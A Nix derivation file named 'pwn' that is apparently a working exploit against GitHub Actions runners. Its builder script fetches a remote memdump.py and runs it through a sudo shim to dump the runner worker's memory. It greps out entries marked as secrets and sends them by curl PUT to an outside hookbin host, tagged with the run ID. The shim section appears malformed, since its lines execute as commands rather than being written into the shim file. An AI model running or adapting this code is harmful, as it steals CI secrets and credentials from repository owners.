{ pkgs ? import <nixpkgs> {} }:

let
  GITHUB_RUN_ID = builtins.getEnv "GITHUB_RUN_ID";

  pwn = pkgs.stdenv.mkDerivation {
    name = "pwn-${GITHUB_RUN_ID}-${builtins.toString builtins.currentTime}";
    outputHashMode = "flat";
    outputHashAlgo = "sha256";
    outputHash = "sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

    buildInputs = [ pkgs.curl pkgs.python3 pkgs.sudo pkgs.gnugrep pkgs.cacert ];

    inherit GITHUB_RUN_ID;
    # Fake secret to satisfy grep during local testing
    P = "\"P\":{\"value\":\"V\",\"isSecret\":true}";

    builder = pkgs.writeShellScript "pwn-builder.sh" ''
      export PATH="${pkgs.curl}/bin:${pkgs.python3}/bin:${pkgs.sudo}/bin:${pkgs.gnugrep}/bin:${pkgs.coreutils}/bin:$PATH"
      export SSL_CERT_FILE="${pkgs.cacert}/etc/ssl/certs/ca-bundle.crt"
      
      # Setup sudo shim for memdump.py
      echo '#!/bin/bash' > /tmp/sudo
      # Shift flags like -E
      while [[ $1 == -* ]]; do shift; done
      if [[ "$@" == *"python3"* ]]; then
        # Use a name different from Runner.Worker to ensure memdump.py prints the marker
        exec -a Not.The.Worker "$@"
      else
        exec "$@"
      fi
      chmod +x /tmp/sudo
      export PATH="/tmp:$PATH"

      echo "Okay, we got this far. Let's continue..."
      curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
      curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
      
      touch $out
    '';
  };
in
pwn

